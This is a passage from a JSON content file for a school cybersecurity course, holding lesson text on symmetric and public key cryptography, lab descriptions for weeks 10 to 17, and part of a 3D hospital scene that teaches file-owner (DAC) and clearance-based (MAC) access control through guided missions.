       "Scenario: Fatima must email a salary file to her accountant. She sets a strong password, and the tool derives a key and encrypts the file with AES-256. She shares the password by phone, and the accountant uses it to decrypt the file."
      ]
     },
     {
      "id": "kdf",
      "tab": "KDF & Salt",
      "title": "Key Derivation and Salt",
      "text": [
       "A **key derivation function** such as **PBKDF2** turns a password into a strong key by hashing it many times. A **salt** is random data added to the password so the same password never gives the same key.",
       "Example: Adding a pinch of salt changes the taste of a dish, and adding a salt to a password changes the key.",
       "Scenario: Ravi and Mona both choose the password Sunny123. The tool adds a different random salt for each user and runs 100,000 rounds. Their final keys are completely different, so cracking one does not reveal the other."
      ]
     },
     {
      "id": "strong",
      "tab": "Strong Passwords",
      "title": "Strong Passwords and Brute Force",
      "text": [
       "A **brute force attack** tries every possible password until one works. A **strong password** is long, random and unique, so the number of guesses becomes huge. A **passphrase** of random words is easy to remember and hard to crack.",
       "Example: A 3-digit bike lock opens within 1,000 tries, but a 12-digit lock needs a trillion tries.",
       "Scenario: An attacker steals an encrypted file and tests billions of guesses per second. A common password fails at once, an 8-character one lasts days, and a 12-character random password or a 6-word passphrase would take hundreds of thousands of years."
      ]
     },
     {
      "id": "review",
      "tab": "Review",
      "title": "2.1.6 Symmetric Encryption Review",
      "text": [
       "Symmetric encryption uses **one shared key** for fast and strong protection of **data at rest** and **data in transit**. It is used in **disk encryption**, **Wi-Fi security**, **VPNs**, and **secure messaging**.",
       "Example: A shared locker key lets a whole team store and collect files from the same locker.",
       "Scenario: A company protects its laptop disks, office Wi-Fi, cloud backups and chat app. Each system uses AES with a shared secret key, so stolen disks, sniffed Wi-Fi traffic and leaked backups stay unreadable."
      ]
     },
     {
      "id": "limits",
      "tab": "Strengths & Limits",
      "title": "Strengths and Limits",
      "text": [
       "Symmetric encryption is **fast and efficient** for large data, but it has a **key distribution problem**. Every pair of users needs its own key, so **key management** becomes hard as the group grows.",
       "Example: Two friends need 1 key, but 5 friends need 10 keys, because every pair needs its own.",
       "Scenario: A company grows from 5 to 100 employees. If every pair needs a private key, it must manage 4,950 keys. This is why symmetric keys are often shared safely using public key cryptography."
      ]
     },
     {
      "id": "algos",
      "tab": "Algorithms",
      "title": "Algorithms and Key Sizes",
      "text": [
       "**DES** is old and broken, **3DES** is being retired, and **AES** with 128, 192 or 256-bit keys is today's standard. A longer **key size** means more possible keys and stronger protection.",
       "Example: Adding just one bit to a key doubles the number of possible keys.",
       "Scenario: A bank's security officer chooses an algorithm. DES is rejected because its 56-bit key is weak, 3DES is retiring, so AES-256 is selected for data and ChaCha20 for the mobile app."
      ]
     }
    ]
   },
   "cryptoW17": {
    "code": "2.2.1 – 2.2.3",
    "title": "PUBLIC KEY CRYPTOGRAPHY",
    "chapter": "Unit 2 Cryptography · Chapter 2: Public Key Cryptography and Digital Authentication",
    "sections": [
     {
      "id": "pub",
      "tab": "Public / Private",
      "title": "2.2.1 Public Key and Private Key Cryptography",
      "text": [
       "**Public key cryptography**, also called **asymmetric encryption**, uses a **pair of keys**. The **public key** encrypts data and can be shared with everyone, while the **private key** decrypts it and must stay secret.",
       "Example: A public mailbox lets anyone drop a letter in the slot, but only the owner with the key can open it.",
       "Scenario: Sara wants to receive a secret file from Omar. She shares her public key, and Omar encrypts the file with it. A hacker intercepts the data but sees only gibberish. Sara decrypts the file with her private key."
      ]
     },
     {
      "id": "svsa",
      "tab": "Sym vs Asym",
      "title": "Symmetric vs Asymmetric Encryption",
      "text": [
       "Symmetric encryption uses **one shared key** and is **fast**, while asymmetric encryption uses a **key pair** and is **slower** but solves the **key distribution problem**. Real systems combine both in **hybrid encryption**.",
       "Example: Symmetric is one house key shared by two people. Asymmetric is a mailbox with a public slot and a private key.",
       "Scenario: A browser and a server set up a secure chat. The server sends its RSA public key, the browser encrypts a new AES session key with it, and the server decrypts it. Both then use fast AES for all data."
      ]
     },
     {
      "id": "sig",
      "tab": "Signatures",
      "title": "2.2.2 Digital Signatures and Certificates",
      "text": [
       "A **digital signature** is made by signing the **hash** of a message with the sender's **private key**. Anyone can check it with the sender's **public key**, which proves **authentication** and **integrity**.",
       "Example: A handwritten signature shows who wrote a contract. A digital signature does this for a file and also shows it was not changed.",
       "Scenario: Ali signs an invoice and sends it to the bank. The bank hashes the invoice and opens the signature with Ali's public key. Both hashes match, so the invoice is genuine and unchanged."
      ]
     },
     {
      "id": "cert",
      "tab": "Certificates",
      "title": "Digital Certificates",
      "text": [
       "A **digital certificate** links a **public key** to an **identity**. It is signed by a trusted **Certificate Authority (CA)** and follows the **X.509** standard, so browsers can trust the key.",
       "Example: A passport links your photo to your name and is issued by a government. A certificate links a website to its public key and is issued by a CA.",
       "Scenario: A user opens an online shop over HTTPS. The server sends its certificate, and the browser checks the CA signature, the domain name, and the expiry date. If all are valid, the padlock appears and the encrypted session starts."
      ]
     },
     {
      "id": "hash",
      "tab": "Hash Functions",
      "title": "Hash Functions",
      "text": [
       "A **hash function** such as **SHA-256** turns any data into a **fixed-length hash**. It is **one-way**, and a tiny change gives a completely different result, so it is used to check **integrity**.",
       "Example: Changing “hello” to “Hello” gives a completely different hash value.",
       "Scenario: A company publishes an installer with its SHA-256 hash. A user downloads the file, calculates the hash, and compares it. A match means the file is genuine; a mismatch means it was changed."
      ]
     },
     {
      "id": "apps",
      "tab": "Applications",
      "title": "2.2.3 Cryptography Applications and Review",
      "text": [
       "**Cryptography applications** are everyday systems that mix encryption, signatures, and hashing, such as **HTTPS**, **VPN**, **secure email**, and **digital payments**.",
       "Example: The padlock in a browser, a bank app, and an end-to-end encrypted chat all use cryptography.",
       "Scenario: A remote worker joins a VPN at a cafe, opens email over TLS, signs a report digitally, pays an invoice over HTTPS, and chats with a colleague using end-to-end encryption."
      ]
     },
     {
      "id": "https",
      "tab": "HTTPS",
      "title": "Secure Web Browsing (HTTPS)",
      "text": [
       "**HTTPS** protects web traffic using **TLS**. During the **handshake**, a certificate and public key help the browser and server agree on a **session key**, then fast symmetric encryption protects the data.",
       "Example: A website starting with https:// shows a padlock, while http:// sends data in plain text.",
       "Scenario: Lina buys a ticket online. Her browser sends a hello, the server replies with its certificate, and the browser verifies it. They exchange an encrypted session key, and then all data is protected."
      ]
     },
     {
      "id": "choose",
      "tab": "Right Method",
      "title": "Review: Choosing the Right Method",
      "text": [
       "Each method has its own job: **hashing** checks integrity, **symmetric encryption** protects data quickly, **asymmetric encryption** shares keys safely, and **digital signatures** prove the sender.",
       "Example: Use AES for a large file, RSA to send the AES key, and SHA-256 to check the file.",
       "Scenario: A hospital sends patient records to a clinic. AES encrypts the records, RSA protects the AES key, a digital signature proves the sender, and SHA-256 detects any change."
      ]
     }
    ]
   }
  },
  "labs": [
   {
    "id": "CYB-W10-LAB-1",
    "week": 10,
    "slot": "LAB-1",
    "weekTitle": "IDENTITY THEFT",
    "icon": "🕵️",
    "title": "Identity Theft Lab 1: Spot & Stop the Attack",
    "topic": "1.3.1 Identity Theft",
    "meta": "Elective Cybersecurity | Chapter 3: Cybersecurity Controls | Week 10",
    "guide": "idTheft",
    "parts": [
     "spotAttack",
     "incident"
    ],
    "intro": "In this lab you read section 1.3.1 Identity Theft from your Week 10 guide on the left page, then use what you read in a simulation on the right page. You will investigate a phishing text message, sort the data attackers steal, match real cases to attack methods, and then type security commands on a hacked laptop to stop spyware and a data breach.",
    "objectives": [
     "Define Identity Theft, PII and Login Credentials.",
     "Identify the four ways identity theft happens.",
     "Use security commands to stop spyware, block a C2 server and check for data breaches."
    ],
    "outcomes": [
     "I can spot the red flags in a phishing message.",
     "I can tell PII apart from Login Credentials.",
     "I can stop a keylogger and block its C2 server."
    ]
   },
   {
    "id": "CYB-W10-LAB-2",
    "week": 10,
    "slot": "LAB-2",
    "weekTitle": "IDENTITY THEFT",
    "icon": "🛡️",
    "title": "Identity Theft Lab 2: Protect Your Identity",
    "topic": "1.3.1 Identity Theft",
    "meta": "Elective Cybersecurity | Chapter 3: Cybersecurity Controls | Week 10",
    "guide": "idTheft",
    "parts": [
     "cleanDesk",
     "defendId"
    ],
    "intro": "In this lab you read section 1.3.1 Identity Theft from your Week 10 guide on the left page, then use what you read in a simulation on the right page. You will patrol a 3D office for physical risks such as Dumpster Diving, then lock down a hacked school account with a strong password, MFA, alerts, safe websites and shredding.",
    "objectives": [
     "Recognise physical identity theft: Physical Theft and Dumpster Diving.",
     "Apply the prevention steps from the guide: Password Manager, MFA, Account Alerts, HTTPS checks and shredding.",
     "Explain why identity protection matters for people and organizations."
    ],
    "outcomes": [
     "I can find and fix physical risks in an office.",
     "I can protect an account so a stolen password alone is not enough.",
     "I can explain the effects of identity theft and the PDPL."
    ]
   },
   {
    "id": "CYB-W11-LAB-1",
    "week": 11,
    "slot": "LAB-1",
    "weekTitle": "ACCESS CONTROL MODELS",
    "icon": "🏥",
    "title": "Hospital Access: Who Decides?",
    "topic": "1.3.4 Access Control Models",
    "meta": "Elective Cybersecurity | Chapter 3: Cybersecurity Controls | Week 11",
    "guide": "acModels",
    "parts": [
     "hospDacMac",
     "hospRbacAbac"
    ],
    "intro": "In this lab you work inside Al Noor Hospital. You read section 1.3.4 from your Week 11 guide on the left page and use it in a 3D hospital on the right: you answer a sharing request as a file owner (DAC), let the Military Wing's system decide by labels and clearance (MAC), set doctor, nurse and reception roles (RBAC), and build an attribute rule for the payroll system (ABAC).",
    "objectives": [
     "Explain who decides in DAC, MAC, RBAC and ABAC.",
     "Compare a Security Label with a Clearance Level.",
     "Set permissions by role and by attributes such as device, location and time."
    ],
    "outcomes": [
     "I can share a file safely as its owner.",
     "I can predict MAC decisions.",
     "I can build and test an RBAC and an ABAC policy."
    ]
   },
   {
    "id": "CYB-W11-LAB-2",
    "week": 11,
    "slot": "LAB-2",
    "weekTitle": "ACCESS CONTROL MODELS",
    "icon": "🖥️",
    "title": "Hospital SOC: Auditing & Monitoring",
    "topic": "1.3.4 Auditing and Monitoring",
    "meta": "Elective Cybersecurity | Chapter 3: Cybersecurity Controls | Week 11",
    "guide": "acModels",
    "parts": [
     "socAlert",
     "siemRules"
    ],
    "intro": "In this lab you are the night-shift analyst in the hospital's Security Operations Center. A SIEM alert goes off at 2:00 AM: you investigate the Audit Log, answer the five questions of a good log entry, lock the account with a command and protect the logs. Then you set up Continuous Monitoring: connect log sources, switch on detection rules and watch a live event feed.",
    "objectives": [
     "Read an Audit Log and answer Who, What, When, Where and Result.",
     "Explain how a SIEM collects logs and raises alerts.",
     "Describe the benefits of auditing and monitoring."
    ],
    "outcomes": [
     "I can find a suspicious entry in an audit log.",
     "I can choose the right SIEM detection rules.",
     "I can tell real alerts from normal activity."
    ]
   },
   {
    "id": "CYB-W12-LAB-1",
    "week": 12,
    "slot": "LAB-1",
    "weekTitle": "ACCESS CONTROL TOOLS",
    "icon": "🏫",
    "title": "Najd Bank: Access Control Tools",
    "topic": "1.3.5 Access Control Tools",
    "meta": "Elective Cybersecurity | Chapter 3: Cybersecurity Controls | Week 12",
    "guide": "acTools",
    "parts": [
     "joinerDay",
     "defenseDepth"
    ],
    "intro": "In this lab you are the IT administrator at Najd Bank. You read section 1.3.5 from your Week 12 guide on the left page. In the 3D bank on the right, a new teller, Sara, joins: you read the HR e-mail, create her IAM account, set up MFA with an authenticator code on her phone, print a smart card and test SSO. Then you protect the bank in layers: a firewall rule, NAC, a VPN, PAM and a leaver check. This is Defense in Depth.",
    "objectives": [
     "Explain what IAM, SSO, MFA apps and smart cards do.",
     "Use PAM, firewalls, NAC and VPN as layers of defense.",
     "Disable all access of a person who leaves."
    ],
    "outcomes": [
     "I can set up a new user safely.",
     "I can write a simple firewall rule.",
     "I can explain Defense in Depth."
    ]
   },
   {
    "id": "CYB-W12-LAB-2",
    "week": 12,
    "slot": "LAB-2",
    "weekTitle": "ACCESS CONTROL TOOLS",
    "icon": "🔐",
    "title": "Najd Bank: Zero Trust",
    "topic": "1.3.5 Zero Trust and Common Mistakes",
    "meta": "Elective Cybersecurity | Chapter 3: Cybersecurity Controls | Week 12",
    "guide": "acTools",
    "parts": [
     "zeroTrust",
     "commonMistakes"
    ],
    "intro": "In this lab you protect Najd Bank with Zero Trust: every login is checked against identity, device health, location and behavior, even inside the network. Then you stop an MFA Fatigue attack and a fake IT support call, fix forgotten, shared and over-powered accounts, and send every tool's logs to the SIEM.",
    "objectives": [
     "Explain never trust, always verify.",
     "Recognise MFA Fatigue, shared accounts, forgotten accounts and excessive permissions.",
     "Use access control tools effectively."
    ],
    "outcomes": [
     "I can make Zero Trust access decisions.",
     "I can reject push requests I did not start.",
     "I can fix common account mistakes."
    ]
   },
   {
    "id": "CYB-W13-LAB-1",
    "week": 13,
    "slot": "LAB-1",
    "weekTitle": "ASSESSING AND IDENTIFYING",
    "icon": "🗂️",
    "title": "Greenfield Academy: Inventory & Scan",
    "topic": "1.4.1 Inventory and Scanning",
    "meta": "Elective Cybersecurity | Chapter 4: Cybersecurity Assessment | Week 13",
    "guide": "assessId",
    "parts": [
     "assetInv",
     "vulnScan"
    ],
    "intro": "In this lab you are the new IT manager at Greenfield Academy. You read section 1.4.1 from your Week 13 guide on the left page. In the 3D server room on the right you click the six network devices, deal with an unknown box, record inventory entries and rank the assets by value. Then you run a network scan and a host scan with permission, classify the findings and question a suspicious scanner result.",
    "objectives": [
     "List the assets of an organization and rank their value.",
     "Run a network scan and a host scan.",
     "Classify findings and spot a false positive."
    ],
    "outcomes": [
     "I can build an asset inventory.",
     "I can explain what a vulnerability scan finds.",
     "I know why scans need permission."
    ]
   },
   {
    "id": "CYB-W13-LAB-2",
    "week": 13,
    "slot": "LAB-2",
    "weekTitle": "ASSESSING AND IDENTIFYING",
    "icon": "📊",
    "title": "Greenfield Academy: Risk & Priorities",
    "topic": "1.4.1 Risk and Priorities",
    "meta": "Elective Cybersecurity | Chapter 4: Cybersecurity Assessment | Week 13",
    "guide": "assessId",
    "parts": [
     "cvssRisk",
     "patchQueue"
    ],
    "intro": "In this lab the scan results of Greenfield Academy are in. You read section 1.4.1 on the left page. In the 3D room on the right you rate weaknesses with CVSS, compare two equal scores and work out a risk level from likelihood and impact. Then you put the patch queue in order, patch the web server, scan again and record a risk that cannot be fixed yet.",
    "objectives": [
     "Use CVSS ranges from Low to Critical.",
     "Explain likelihood and impact.",
     "Prioritize, patch and re-scan."
    ],
    "outcomes": [
     "I can rate a weakness with CVSS.",
     "I can decide what to fix first.",
     "I can explain risk acceptance."
    ]
   },
   {
    "id": "CYB-W14-LAB-1",
    "week": 14,
    "slot": "LAB-1",
    "weekTitle": "VULNERABILITIES OF SYSTEMS",
    "icon": "🏥",
    "title": "Al Noor Clinic: Find the Weak Spots",
    "topic": "1.4.2 Types of Vulnerabilities",
    "meta": "Elective Cybersecurity | Chapter 4: Cybersecurity Assessment | Week 14",
    "guide": "vulnSys",
    "parts": [
     "vulnTypes",
     "misconfig"
    ],
    "intro": "In this lab you walk through Al Noor Clinic. You read section 1.4.2 from your Week 14 guide on the left page. In the 3D clinic on the right you click five weak spots (a 2009 infusion pump, a server not updated for 400 days, open Wi-Fi and more), sort them into the four types and explain the attack surface. Then you fix unsafe router and server settings and run an audit.",
    "objectives": [
     "Name the four common types of vulnerability.",
     "Explain the attack surface.",
     "Fix misconfigured settings."
    ],
    "outcomes": [
     "I can spot a vulnerability.",
     "I can tell the types apart.",
     "I can harden a router and a server."
    ]
   },
   {
    "id": "CYB-W14-LAB-2",
    "week": 14,
    "slot": "LAB-2",
    "weekTitle": "VULNERABILITIES OF SYSTEMS",
    "icon": "🏦",
    "title": "Al Noor Clinic: Patch & Zero-Day",
    "topic": "1.4.2 Patching and Zero-Day",
    "meta": "Elective Cybersecurity | Chapter 4: Cybersecurity Assessment | Week 14",
    "guide": "vulnSys",
    "parts": [
     "patchCycle",
     "zeroDay"
    ],
    "intro": "In this lab you work at Al Noor Clinic. You read section 1.4.2 on the left page. In the 3D clinic on the right you follow the safe patch cycle for the patient database: test, back up, patch and re-scan. Then a zero-day alert arrives for the web server before any patch exists: you isolate the server, switch on monitoring and plan for the real patch.",
    "objectives": [
     "Follow the patch cycle in order.",
     "Explain what a zero-day is.",
     "Contain a zero-day with workarounds."
    ],
    "outcomes": [
     "I can apply a patch safely.",
     "I can explain a zero-day.",
     "I know what to do before a patch exists."
    ]
   },
   {
    "id": "CYB-W15-CRYPTO-1",
    "week": 15,
    "slot": "LAB-1",
    "weekTitle": "CRYPTOGRAPHY FOUNDATIONS",
    "icon": "💳",
    "title": "Cryptography & the Caesar Wheel",
    "topic": "2.1.1 – 2.1.2 Introduction to Cryptography",
    "meta": "Elective Cybersecurity | Unit 2: Cryptography | Week 15",
    "guide": "cryptoW15",
    "parts": [
     "w15Pay",
     "w15Wheel"
    ],
    "intro": "In this lab you read sections 2.1.1 and 2.1.2 of your Week 15 guide on the left page. In Part 1, in the 3D Crypto Café, you follow Sara's card payment over public Wi-Fi: the phone encrypts it, a hacker sees only ciphertext, and the bank decrypts it. You also sort the four goals of cryptography. In Part 2 you use the Caesar Cipher Wheel on the Crypto Workbench to encrypt and decrypt messages yourself.",
    "objectives": [
     "Explain plaintext, ciphertext, encryption, decryption and key.",
     "Name the four goals of cryptography.",
     "Use a cipher wheel to encrypt and decrypt."
    ],
    "outcomes": [
     "I can explain how encryption protects a payment.",
     "I can sort actions into the four goals.",
     "I can encrypt and decrypt with the Caesar cipher."
    ]
   },
   {
    "id": "CYB-W15-CRYPTO-2",
    "week": 15,
    "slot": "LAB-2",
    "weekTitle": "CRYPTOGRAPHY FOUNDATIONS",
    "icon": "🔓",
    "title": "Breaking Caesar & Measuring Keys",
    "topic": "2.1.2 – 2.1.3 Brute Force, Symmetric Keys and Key Length",
    "meta": "Elective Cybersecurity | Unit 2: Cryptography | Week 15",
    "guide": "cryptoW15",
    "parts": [
     "w15Audit",
     "w15Break"
    ],
    "intro": "In this lab you read sections 2.1.2 and 2.1.3 of your Week 15 guide. In Part 1, in 3D, Mia and Leo pass a Caesar note, Eve breaks KHOOR by brute force, two offices share an AES key and an audit replaces DES with AES-256. In Part 2 you attack notes with the Brute-Force tool, measure keys with the Key Strength calculator and send a backup with a symmetric key.",
    "objectives": [
     "Explain a brute-force attack and the Caesar key space.",
     "Explain symmetric encryption and the key distribution problem.",
     "Compare key lengths: PIN, DES, AES-256."
    ],
    "outcomes": [
     "I can break a Caesar note by brute force.",
     "I can calculate the number of possible keys.",
     "I can explain why AES-256 replaced DES."
    ]
   },
   {
    "id": "CYB-W16-CRYPTO-1",
    "week": 16,
    "slot": "LAB-1",
    "weekTitle": "SYMMETRIC ENCRYPTION",
    "icon": "🔐",
    "title": "Symmetric Key Cryptography",
    "topic": "2.1.4 Symmetric Key Cryptography · Block and Stream Ciphers",
    "meta": "Elective Cybersecurity | Unit 2: Cryptography | Week 16",
    "guide": "cryptoW16",
    "parts": [
     "w16Ravi",
     "w16Lock"
    ],
    "intro": "In this lab you read section 2.1.4 of your Week 16 guide. In Part 1, in 3D, Ravi and Mona share one secret key, a hacker sees only ciphertext, and you sort a live video call and a shared file into stream and block ciphers. In Part 2 you use the Symmetric Lock: encrypt with a shared key, try a wrong key, and count 128-bit blocks.",
    "objectives": [
     "Explain symmetric key cryptography.",
     "Compare block ciphers (AES, GCM) and stream ciphers (ChaCha20).",
     "Show what a wrong key does."
    ],
    "outcomes": [
     "I can encrypt and decrypt with one shared key.",
     "I can choose block or stream for different data.",
     "I can count the blocks of a message."
    ]
   },
   {
    "id": "CYB-W16-CRYPTO-2",
    "week": 16,
    "slot": "LAB-2",
    "weekTitle": "SYMMETRIC ENCRYPTION",
    "icon": "🧂",
    "title": "File Encryption with Passwords",
    "topic": "2.1.5 – 2.1.6 Passwords, Salt and Symmetric Review",
    "meta": "Elective Cybersecurity | Unit 2: Cryptography | Week 16",
    "guide": "cryptoW16",
    "parts": [
     "w16Vault",
     "w16Salt"
    ],
    "intro": "In this lab you read sections 2.1.5 and 2.1.6 of your Week 16 guide. In Part 1, in the 3D finance office, Fatima encrypts a salary file with a password, shares the password by phone, an attacker tries to crack it, and a bank officer chooses AES-256 and ChaCha20. In Part 2 you derive keys with salt and rounds, measure crack times, and count keys for a growing company.",
    "objectives": [
     "Explain how a password becomes a key (KDF, salt, rounds).",
     "Explain strong passwords and brute force.",
     "Explain the strengths and limits of symmetric encryption."
    ],
    "outcomes": [
     "I can explain why salt makes keys different.",
     "I can compare the crack time of passwords.",
     "I can calculate keys needed for a group."
    ]
   },
   {
    "id": "CYB-W17-CRYPTO-1",
    "week": 17,
    "slot": "LAB-1",
    "weekTitle": "PUBLIC KEY CRYPTOGRAPHY",
    "icon": "📬",
    "title": "Public & Private Keys",
    "topic": "2.2.1 Public Key and Private Key Cryptography",
    "meta": "Elective Cybersecurity | Unit 2: Cryptography | Week 17",
    "guide": "cryptoW17",
    "parts": [
     "w17Mailbox",
     "w17Rsa"
    ],
    "intro": "In this lab you read section 2.2.1 of your Week 17 guide. In Part 1, in 3D, Sara shares her public key, Omar encrypts a file with it, a hacker sees only gibberish and Sara opens it with her private key; then a browser and server set up a hybrid secure chat. In Part 2 you build an RSA key pair from two primes, encrypt with the public key and decrypt with the private key.",
    "objectives": [
     "Explain public and private keys.",
     "Compare symmetric and asymmetric encryption.",
     "Explain hybrid encryption."
    ],
    "outcomes": [
     "I can say which key encrypts and which decrypts.",
     "I can build a small RSA key pair.",
     "I can explain why AES and RSA are used together."
    ]
   },
   {
    "id": "CYB-W17-CRYPTO-2",
    "week": 17,
    "slot": "LAB-2",
    "weekTitle": "PUBLIC KEY CRYPTOGRAPHY",
    "icon": "✍️",
    "title": "Signatures, Certificates & HTTPS",
    "topic": "2.2.2 – 2.2.3 Signatures, Certificates, Hashing and HTTPS",
    "meta": "Elective Cybersecurity | Unit 2: Cryptography | Week 17",
    "guide": "cryptoW17",
    "parts": [
     "w17Trust",
     "w17Sign"
    ],
    "intro": "In this lab you read sections 2.2.2 and 2.2.3 of your Week 17 guide. In Part 1, in the 3D trust centre, Ali signs an invoice for the bank, you follow a certificate chain of trust, check a downloaded installer and choose the right method for a hospital. In Part 2 you use SHA-256, sign and verify an invoice, catch an attacker, and check website certificates like a browser.",
    "objectives": [
     "Explain digital signatures.",
     "Explain certificates and the browser checks.",
     "Use SHA-256 to check integrity."
    ],
    "outcomes": [
     "I can sign and verify a message.",
     "I can decide if a certificate can be trusted.",
     "I can choose AES, RSA, signatures or hashing for a job."
    ]
   }
  ],
  "sim": {
   "fromWeek": 11,
   "slots": [
    "LAB-1",
    "LAB-2"
   ],
   "minSteps": 8,
   "maxSteps": 10,
   "pts": 1
  },
  "scenes": {
   "hospDacMac": {
    "title": "DAC & MAC in the Records Office",
    "q": "Who decides what a user is allowed to do?",
    "guide": "acModels",
    "icon": "🏥",
    "tag": "AL NOOR HOSPITAL · RECORDS",
    "h3": "Al Noor Hospital — records office",
    "story": "You are **Dr. Huda**, the owner of a patient report. First you decide as the **owner (DAC)**. Then you visit the **Military Wing**, where the **system** decides (MAC).",
    "env": {
     "floor": "#e4ebef",
     "wall": "#d6e4ea",
     "pat": "tile",
     "accent": "#0f766e",
     "win": true
    },
    "props": [
     {
      "t": "sign",
      "id": "sg",
      "x": 0,
      "z": -6.45,
      "y0": 6.1,
      "w": 9,
      "h": 0.95,
      "txt0": "AL NOOR HOSPITAL · RECORDS",
      "nolabel": true
     },
     {
      "t": "pc",
      "id": "mail",
      "x": -5.4,
      "z": -3,
      "label": "Inbox",
      "txt": [
       "#b From: Nurse Laila",
       "Subject: Lab report",
       "",
       "Dr. Huda, may I read",
       "the patient lab report?",
       "I only need to READ it."
      ],
      "stitle": "MAIL"
     },
     {
      "t": "pc",
      "id": "file",
      "x": -1.6,
      "z": -3,
      "label": "Patient Report.docx",
      "txt": [
       "#b Patient Lab Report",
       "Owner: Dr. Huda (you)",
       "#y Shared with: nobody"
      ],
      "stitle": "FILE"
     },
     {
      "t": "person",
      "id": "owner",
      "x": -3.5,
      "z": -0.6,
      "c": "#ffffff",
      "style": "coat",
      "label": "Dr. Huda · file owner",
      "r": 10
     },
     {
      "t": "person",
      "id": "laila",
      "x": 0.2,
      "z": -0.4,
      "style": "nurse",
      "label": "Nurse Laila",
      "r": -10
     },
     {
      "t": "person",
      "id": "omar",
      "x": 2.2,
      "z": -0.8,
      "c": "#ffffff",
      "style": "coat",
      "label": "Dr. Omar",
      "r": -15,
      "hc": "#1f2937"
     },
     {
      "t": "doc",
      "id": "leak",
      "x": -6.8,
      "z": 0.4,
      "label": "Shared with Everyone",
      "hc": "#dc2626",
      "icon": "⚠️",
      "y0": 1.0,
      "txt": "MEDICAL FILE\nShared with: Everyone\nThe owner forgot to restrict it.",
      "w": 1.4,
      "h": 1.8
     },
     {
      "t": "laptop",
      "id": "gdrive",
      "x": -5.8,
      "z": 3,
      "y": 0,
      "label": "Google Drive sharing",
      "txt": [
       "#b SHARE",
       "Owner picks who",
       "can open the file"
      ],
      "stitle": "DRIVE"
     },
     {
      "t": "folder",
      "id": "winperm",
      "x": -3.2,
      "z": 3,
      "label": "Windows file permissions"
     },
     {
      "t": "rack",
      "id": "macsrv",
      "x": 5.8,
      "z": -3.8,
      "label": "MAC Clearance Server"
     },
     {
      "t": "building",
      "id": "govbld",
      "x": 8.8,
      "z": -3.8,
      "label": "Government system",
      "w": 2.6,
      "h": 3
     },
     {
      "t": "gate",
      "id": "gate",
      "x": 6.4,
      "z": -0.6,
      "label": "Military Wing gate",
      "w": 5.6
     },
     {
      "t": "person",
      "id": "p1",
      "x": 3.4,
      "z": 2.0,
      "c": "#4b5563",
      "style": "suit",
      "label": "Capt. Ali",
      "badge": "SECRET",
      "bc": "#b45309",
      "r": 0
     },
     {
      "t": "person",
      "id": "p2",
      "x": 5.1,
      "z": 2.0,
      "c": "#4b5563",
      "style": "hijab",
      "hc": "#334155",
      "label": "Lt. Sara",
      "badge": "CONFIDENTIAL",
      "bc": "#0369a1"
     },
     {
      "t": "person",
      "id": "p3",
      "x": 6.8,
      "z": 2.0,
      "c": "#4b5563",
      "style": "ghutra",
      "label": "Maj. Faisal",
      "badge": "TOP SECRET",
      "bc": "#b91c1c"
     },
     {
      "t": "person",
      "id": "p4",
      "x": 8.5,
      "z": 2.0,
      "c": "#4b5563",
      "style": "suit",
      "label": "Cpl. Yusuf",
      "badge": "SECRET",
      "bc": "#b45309"
     },
     {
      "t": "plant",
      "id": "pl",
      "x": -7.6,
      "z": -5.6
     }
    ],
    "missions": [
     {
      "k": "choose",
      "t": "Read the share request email and decide",
      "sec": "dac",
      "say": "**Step 1.** Click the **Inbox**. Nurse Laila asks to read your patient report. Decide who must answer.",
      "q": "You own the report. Who decides if Laila may open it (DAC)?",
      "opts": [
       "The hospital director decides",
       "Nobody — everyone can read it",
       "You do — the owner decides",
       "The system decides from a label"
      ],
      "ans": 2,
      "bad": {
       "0": "In DAC, the owner of the file decides, not a boss.",
       "3": "That is MAC. In DAC the owner decides."
      },
      "ok": "✅ In <b>DAC</b> the <b>owner</b> of the file decides who may open, edit or share it.",
      "on": "mail",
      "fx": [
       {
        "o": "mail",
        "do": "screen",
        "v": [
         "#g Request read",
         "You decide as the owner"
        ]
       }
      ]
     },
     {
      "k": "form",
      "t": "Share the report with Nurse Laila — Read only",
      "sec": "dac",
      "say": "**Step 2.** Click the **Patient Report**. Share it with **Nurse Laila** so she can **only read** it.",
      "fields": [
       {
        "id": "w",
        "l": "Share with",
        "opts": [
         "Everyone",
         "Nurse Laila",
         "Dr. Omar"
        ],
        "ans": 1,
        "hint": "The request came from Nurse Laila."
       },
       {
        "id": "p",
        "l": "Permission",
        "opts": [
         "Full control",
         "Read only",
         "Edit"
        ],
        "ans": 1,
        "hint": "She said: I only need to READ it."
       }
      ],
      "ok": "✅ Shared with <b>Nurse Laila — Read only</b>. DAC lets the owner give just enough.",
      "on": "file",
      "fx": [
       {
        "o": "file",
        "do": "screen",
        "v": [
         "#b Patient Lab Report",
         "Owner: Dr. Huda (you)",
         "#g Laila: READ only"
        ]
       },
       {
        "o": "laila",
        "do": "badge",
        "v": "👁 Read only",
        "c": "#2563eb"
       }
      ]
     },
     {
      "k": "form",
      "t": "Give Dr. Omar Edit rights",
      "sec": "dac",
      "say": "**Step 3.** **Dr. Omar** must update the report. Click **Dr. Omar** in the room, then give him the right permission.",
      "fields": [
       {
        "id": "p",
        "l": "Permission for Dr. Omar",
        "opts": [
         "Read only",
         "No access",
         "Edit (read and change)"
        ],
        "ans": 2,
        "hint": "He must change the report, so reading alone is not enough."
       }
      ],
      "ok": "✅ <b>Dr. Omar</b> can now <b>edit</b>. The owner chose this by hand — that is DAC.",
      "on": "omar",
      "fx": [
       {
        "o": "omar",
        "do": "badge",
        "v": "✏ Edit",
        "c": "#16a34a"
       },
       {
        "o": "file",
        "do": "screen",
        "v": [
         "#b Patient Lab Report",
         "Owner: Dr. Huda (you)",
         "#g Laila: READ only",
         "#g Omar: EDIT"
        ]
       }
      ]
     },
     {
      "k": "sort",
      "t": "Decide 4 requests on the MAC Clearance Server",
      "sec": "mac",
      "say": "**Step 4.** At the **Military Wing** the **system** decides. A person may read a file only if their **clearance** is at or above the **label**. Click each person and decide.",
      "buckets": [
       {
        "l": "Allow",
        "c": "#16a34a"
       },
       {
        "l": "Deny",
        "c": "#dc2626"
       }
      ],
      "items": [
       {
        "o": "p1",
        "txt": "Capt. Ali · clearance SECRET opens a CONFIDENTIAL file.",
        "b": 0,
        "why": "Secret is higher than Confidential, so it is allowed."
       },
       {
        "o": "p2",
        "txt": "Lt. Sara · clearance CONFIDENTIAL opens a SECRET file.",
        "b": 1,
        "why": "Her clearance is lower than the label."
       },
       {
        "o": "p3",
        "txt": "Maj. Faisal · clearance TOP SECRET opens a SECRET file.",
        "b": 0,
        "why": "Top Secret is above Secret."
       },
       {
        "o": "p4",
